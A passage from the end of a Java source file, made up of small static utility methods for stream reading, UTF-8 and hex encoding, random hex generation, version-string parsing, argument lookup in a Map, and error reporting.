        while ((n = is.read(buf)) >= 0) out.write(buf, 0, n);
        return out.toByteArray();
    }

    private static byte[] utf8Bytes(String s) {
        try { return s.getBytes("UTF-8"); } catch (Throwable t) { return s.getBytes(); }
    }

    private static String randomHex(int n) {
        byte[] b = new byte[n];
        new SecureRandom().nextBytes(b);
        return hexEncode(b);
    }

    private static String hexEncode(byte[] b) {
        StringBuffer sb = new StringBuffer(b.length * 2);
        for (int i = 0; i < b.length; i++) {
            int v = b[i] & 0xff;
            sb.append(HEX.charAt(v >>> 4));
            sb.append(HEX.charAt(v & 0x0f));
        }
        return sb.toString();
    }

    private static int parseTargetMajor(String v) {
        int dot = v.indexOf('.');
        String s = dot > 0 ? v.substring(0, dot) : v;
        try { return Integer.parseInt(s.trim()); } catch (Throwable t) { return 52; }
    }

    private static boolean isTrue(String s) {
        return "1".equals(s) || "true".equalsIgnoreCase(s);
    }

    private static String stringVal(Object v) {
        if (v == null) return "";
        if (v instanceof byte[]) {
            try { return new String((byte[]) v, "UTF-8"); } catch (Throwable t) { return new String((byte[]) v); }
        }
        return String.valueOf(v);
    }

    private static String argString(Map args, String key, String def) {
        Object v = args.get(key);
        if (v == null) return def;
        return stringVal(v);
    }

    private static void setErr(Map out, String code, String msg) {
        out.put("ok", "0");
        out.put("error_code", code);
        out.put("error_message", msg == null ? code : msg);
    }
}
